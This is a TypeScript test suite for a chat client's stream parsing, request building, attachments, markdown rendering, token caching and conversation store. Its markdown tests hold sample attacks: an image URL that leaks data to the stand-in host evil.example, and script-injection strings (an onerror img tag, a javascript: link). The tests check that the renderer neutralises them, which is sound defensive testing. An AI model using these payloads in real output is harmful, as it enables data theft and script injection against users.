import { describe, expect, it, vi } from 'vitest'

import { blockedAsMixedContent, failureOf } from '@/api/gateway'
import { check, formatBytes, kindOf, MAX_BYTES, readAttachment, unsupportedBy } from '@/lib/chat/attachments'
import { chatMarkdown } from '@/lib/chat/markdown'
import { buildRequest, toTurns } from '@/lib/chat/request'
import { readSse } from '@/lib/chat/sse'
import { memoryStore, titleFrom } from '@/lib/chat/store'
import { applyStreamEvent, emptyStream, keptBlocks } from '@/lib/chat/stream'
import { ChatTokenSource } from '@/lib/chat/token'
import type { AssistantMessage, ChatMessage, ChatModel, Conversation, UserMessage } from '@/lib/chat/types'

const CLAUDE: ChatModel = { id: 'claude-fast', vision: true, documents: true, reasoning: true, maxOutputTokens: 64000 }
const LOCAL: ChatModel = { id: 'local-chat', vision: false, documents: false, reasoning: false }

function stream(...chunks: (string | Uint8Array)[]): ReadableStream<Uint8Array> {
  const enc = new TextEncoder()
  return new ReadableStream({
    start(c) {
      for (const chunk of chunks) c.enqueue(typeof chunk === 'string' ? enc.encode(chunk) : chunk)
      c.close()
    },
  })
}

async function collect(body: ReadableStream<Uint8Array>) {
  const out = []
  for await (const e of readSse(body)) out.push(e)
  return out
}

const user = (text: string, extra: Partial<UserMessage> = {}): UserMessage => ({ role: 'user', id: text, text, attachments: [], createdAt: '', ...extra })
const assistant = (model: string, blocks: AssistantMessage['blocks'], extra: Partial<AssistantMessage> = {}): AssistantMessage => ({
  role: 'assistant',
  id: `${model}-${blocks.length}`,
  model,
  blocks,
  reasoningRequested: true,
  createdAt: '',
  ...extra,
})

describe('server-sent events', () => {
  it('reads events cut anywhere, CRLF, comments and multi-line data', async () => {
    const euro = new TextEncoder().encode('€')
    const events = await collect(
      stream(
        ': keep-alive\n\nevent: message_start\nda',
        'ta: {"a":1}\n\n',
        'event: x\r\ndata: one\r',
        '\ndata: two\r\n\r\n',
        'data: ',
        euro.slice(0, 2),
        euro.slice(2),
        '\n\ndata: last without blank line',
      ),
    )
    expect(events).toEqual([
      { event: 'message_start', data: '{"a":1}' },
      { event: 'x', data: 'one\ntwo' },
      { event: 'message', data: '€' },
      { event: 'message', data: 'last without blank line' },
    ])
  })
})

describe('the Messages stream', () => {
  const fold = (events: [string, unknown][]) => events.reduce((s, [name, data]) => applyStreamEvent(s, name, JSON.stringify(data)), emptyStream())

  it('builds signed reasoning and the answer, with usage and stop reason', () => {
    const s = fold([
      ['message_start', { type: 'message_start', message: { usage: { input_tokens: 12 } } }],
      ['content_block_start', { type: 'content_block_start', index: 0, content_block: { type: 'thinking', thinking: '', signature: '' } }],
      ['content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'thinking_delta', thinking: 'Let me ' } }],
      ['content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'thinking_delta', thinking: 'think.' } }],
      ['content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'signature_delta', signature: 'sig' } }],
      ['content_block_start', { type: 'content_block_start', index: 1, content_block: { type: 'tool_use', id: 't', name: 'x' } }],
      ['content_block_start', { type: 'content_block_start', index: 2, content_block: { type: 'text', text: '' } }],
      ['content_block_delta', { type: 'content_block_delta', index: 2, delta: { type: 'text_delta', text: 'Ciao' } }],
      ['ping', { type: 'ping' }],
      ['message_delta', { type: 'message_delta', delta: { stop_reason: 'end_turn' }, usage: { output_tokens: 5 } }],
      ['message_stop', { type: 'message_stop' }],
    ])
    expect(s.done).toBe(true)
    expect(s.stopReason).toBe('end_turn')
    expect([s.inputTokens, s.outputTokens]).toEqual([12, 5])
    expect(keptBlocks(s)).toEqual([
      { type: 'thinking', thinking: 'Let me think.', signature: 'sig' },
      { type: 'text', text: 'Ciao' },
    ])
  })

  it('ends on an error event with the provider message, and ignores what it cannot parse', () => {
    const s = applyStreamEvent(applyStreamEvent(emptyStream(), 'x', 'not json'), 'error', JSON.stringify({ type: 'error', error: { type: 'overloaded_error', message: 'Overloaded' } }))
    expect(s.done).toBe(true)
    expect(s.error).toEqual({ kind: 'stream', detail: 'Overloaded' })
  })
})

describe('the Messages request', () => {
  it('sends signed reasoning back only to the model that wrote it, and only when complete', () => {
    const history: ChatMessage[] = [
      user('one'),
      assistant('claude-fast', [
        { type: 'thinking', thinking: 'hmm', signature: 'sig' },
        { type: 'redacted_thinking', data: 'opaque' },
        { type: 'text', text: 'first' },
      ]),
      user('two'),
      assistant('claude-fast', [{ type: 'thinking', thinking: 'cut', signature: '' }, { type: 'text', text: 'partial' }], { stopReason: 'aborted' }),
      user('three'),
    ]
    const same = toTurns(history, CLAUDE)
    expect(same[1].content).toEqual([
      { type: 'thinking', thinking: 'hmm', signature: 'sig' },
      { type: 'redacted_thinking', data: 'opaque' },
      { type: 'text', text: 'first' },
    ])
    expect(same[3].content).toEqual([{ type: 'text', text: 'partial' }])
    const other = toTurns(history, LOCAL)
    expect(other[1].content).toEqual([{ type: 'text', text: 'first' }])
  })

  it('leaves out a failed turn with nothing to say and merges the user turns around it', () => {
    const turns = toTurns([user('one'), assistant('claude-fast', [], { error: { kind: 'network' } }), user('again')], CLAUDE)
    expect(turns).toEqual([{ role: 'user', content: [{ type: 'text', text: 'one' }, { type: 'text', text: 'again' }] }])
  })

  it('puts attachments before the text, and notes those the model cannot read', () => {
    const message = user('look', {
      attachments: [
        { kind: 'image', name: 'a.png', mediaType: 'image/png', size: 3, data: 'AAA' },
        { kind: 'pdf', name: 'b.pdf', mediaType: 'application/pdf', size: 3, data: 'BBB' },
        { kind: 'text', name: 'c "d".md', mediaType: 'text/markdown', size: 2, data: '# x' },
      ],
    })
    expect(toTurns([message], CLAUDE)[0].content).toEqual([
      { type: 'image', source: { type: 'base64', media_type: 'image/png', data: 'AAA' } },
      { type: 'document', source: { type: 'base64', media_type: 'application/pdf', data: 'BBB' }, title: 'b.pdf' },
      { type: 'text', text: `<file name="c 'd'.md">\n# x\n</file>` },
      { type: 'text', text: 'look' },
    ])
    const local = toTurns([message], LOCAL)[0].content
    expect(local[0]).toEqual({ type: 'text', text: '[image not sent, the model does not read images: a.png]' })
    expect(local[1]).toEqual({ type: 'text', text: '[PDF not sent, the model does not read documents: b.pdf]' })
  })

  it('asks for reasoning only of models that take it, and bounds the output', () => {
    const on = buildRequest([user('hi')], CLAUDE, { enabled: true, effort: 'high' })
    expect(on).toMatchObject({ model: 'claude-fast', stream: true, max_tokens: 32000, thinking: { type: 'adaptive', display: 'summarized' }, output_config: { effort: 'high' } })
    const off = buildRequest([user('hi')], CLAUDE, { enabled: false, effort: 'high' })
    expect(off.thinking).toBeUndefined()
    expect(off.output_config).toBeUndefined()
    const local = buildRequest([user('hi')], LOCAL, { enabled: true, effort: 'high' })
    expect(local.thinking).toBeUndefined()
    expect(local.max_tokens).toBe(8192)
  })
})

describe('attachments', () => {
  it('knows images, PDFs and text files, by type or extension', () => {
    expect(kindOf({ name: 'a.png', type: 'image/png' })).toBe('image')
    expect(kindOf({ name: 'a.svg', type: 'image/svg+xml' })).toBeNull()
    expect(kindOf({ name: 'a.pdf', type: 'application/pdf' })).toBe('pdf')
    expect(kindOf({ name: 'a.pdf', type: '' })).toBe('pdf')
    expect(kindOf({ name: 'main.rs', type: '' })).toBe('text')
    expect(kindOf({ name: 'data.json', type: 'application/json' })).toBe('text')
    expect(kindOf({ name: 'a.zip', type: 'application/zip' })).toBeNull()
  })

  it('refuses what the model does not read, and files over the limit, before reading', () => {
    expect(check({ name: 'a.png', type: 'image/png', size: 10 }, LOCAL)).toEqual({ reason: 'no_vision' })
    expect(check({ name: 'a.pdf', type: 'application/pdf', size: 10 }, LOCAL)).toEqual({ reason: 'no_documents' })
    expect(check({ name: 'a.png', type: 'image/png', size: MAX_BYTES.image + 1 }, CLAUDE)).toEqual({ reason: 'too_large', limit: MAX_BYTES.image })
    expect(check({ name: 'a.exe', type: 'application/x-msdownload', size: 10 }, CLAUDE)).toEqual({ reason: 'unsupported' })
    expect(check({ name: 'a.txt', type: 'text/plain', size: 10 }, LOCAL)).toBeNull()
    expect(unsupportedBy([{ kind: 'image', name: 'a', mediaType: 'image/png', size: 1, data: '' }], LOCAL)).toHaveLength(1)
    expect(formatBytes(5 * 1024 * 1024)).toBe('5 MB')
  })

  it('reads images as base64 and text as UTF-8, refusing text that is not', async () => {
    const png = await readAttachment(new File([new Uint8Array([1, 2, 3])], 'a.png', { type: 'image/png' }), CLAUDE)
    expect(png).toEqual({ kind: 'image', name: 'a.png', mediaType: 'image/png', size: 3, data: 'AQID' })
    const md = await readAttachment(new File(['# ciao'], 'n.md', { type: 'text/markdown' }), LOCAL)
    expect(md).toMatchObject({ kind: 'text', data: '# ciao' })
    const bad = await readAttachment(new File([new Uint8Array([0xff, 0xfe, 0x00])], 'x.txt', { type: 'text/plain' }), LOCAL)
    expect(bad).toEqual({ reason: 'not_utf8' })
  })
})

describe('model output', () => {
  const html = (src: string) => chatMarkdown().render(src)

  it('never loads an image: it becomes a link the user may open', () => {
    const out = html('![secret](https://evil.example/x?d=abc)')
    expect(out).not.toContain('<img')
    expect(out).toContain('<a href="https://evil.example/x?d=abc" target="_blank" rel="noreferrer noopener">🖼 secret</a>')
  })

  it('keeps raw HTML as text and links only to web pages, in a new tab without Referer', () => {
    const out = html('<img src=x onerror=alert(1)> [a](https://ok.example) [b](javascript:alert(1)) [c](/settings)')
    expect(out).toContain('&lt;img src=x onerror=alert(1)&gt;')
    expect(out).toContain('<a href="https://ok.example" target="_blank" rel="noreferrer noopener">a</a>')
    expect(out).toContain('<span>b</span>')
    expect(out).toContain('<span>c</span>')
    expect(out).not.toContain('javascript:')
  })
})

describe('the chat token', () => {
  it('is reused until a minute before expiry, then asked again; concurrent callers share one request', async () => {
    let now = Date.parse('2026-12-18T10:00:00Z')
    let n = 0
    const issue = vi.fn(async () => ({ token: `t${++n}`, expires_at: new Date(now + 15 * 60_000).toISOString() }))
    const source = new ChatTokenSource(issue, () => now)
    expect(await Promise.all([source.get(), source.get()])).toEqual(['t1', 't1'])
    now += 13 * 60_000
    expect(await source.get()).toBe('t1')
    now += 61_000
    expect(await source.get()).toBe('t2')
    expect(await source.get(true)).toBe('t3')
    expect(issue).toHaveBeenCalledTimes(3)
  })
})

describe('the node', () => {
  it('turns its errors into failures the page translates', async () => {
    const res = (status: number, headers: Record<string, string> = {}) =>
      new Response(JSON.stringify({ type: 'error', error: { type: 'x', message: 'nope' } }), { status, headers })
    expect(await failureOf(res(401))).toEqual({ kind: 'unauthorized', status: 401, detail: 'nope' })
    expect(await failureOf(res(413))).toMatchObject({ kind: 'too_large' })
    expect(await failureOf(res(429, { 'retry-after': '7' }))).toMatchObject({ kind: 'rate_limited', retryAfter: 7 })
    expect(await failureOf(res(502))).toMatchObject({ kind: 'provider', detail: 'nope' })
  })

  it('knows when the browser would block an http node from an https console', () => {
    expect(blockedAsMixedContent('http://10.0.0.1:8088', 'https:')).toBe(true)
    expect(blockedAsMixedContent('https://llm.example.com', 'https:')).toBe(false)
    expect(blockedAsMixedContent('http://127.0.0.1:9088', 'http:')).toBe(false)
  })
})

describe('conversations', () => {
  it('are listed per owner, newest first, and deleted per owner', async () => {
    const store = memoryStore()
    const conv = (id: string, owner: string, updatedAt: string): Conversation => ({ id, owner, title: id, createdAt: updatedAt, updatedAt, messages: [user(id)] })
    await store.put(conv('a', 'u:o1', '2026-12-18T10:00:00Z'))
    await store.put(conv('b', 'u:o1', '2026-12-18T11:00:00Z'))
    await store.put(conv('c', 'u:o2', '2026-12-18T12:00:00Z'))
    expect((await store.list('u:o1')).map((c) => c.id)).toEqual(['b', 'a'])
    expect((await store.get('a'))?.messages).toHaveLength(1)
    await store.removeAll('u:o1')
    expect(await store.list('u:o1')).toEqual([])
    expect(await store.list('u:o2')).toHaveLength(1)
  })

  it('take their title from the first line of the first message', () => {
    expect(titleFrom('  Come funziona il budget?\naltro', 'x')).toBe('Come funziona il budget?')
    expect(titleFrom('', 'report.pdf')).toBe('report.pdf')
    expect(titleFrom('a'.repeat(80), 'x')).toHaveLength(60)
  })
})
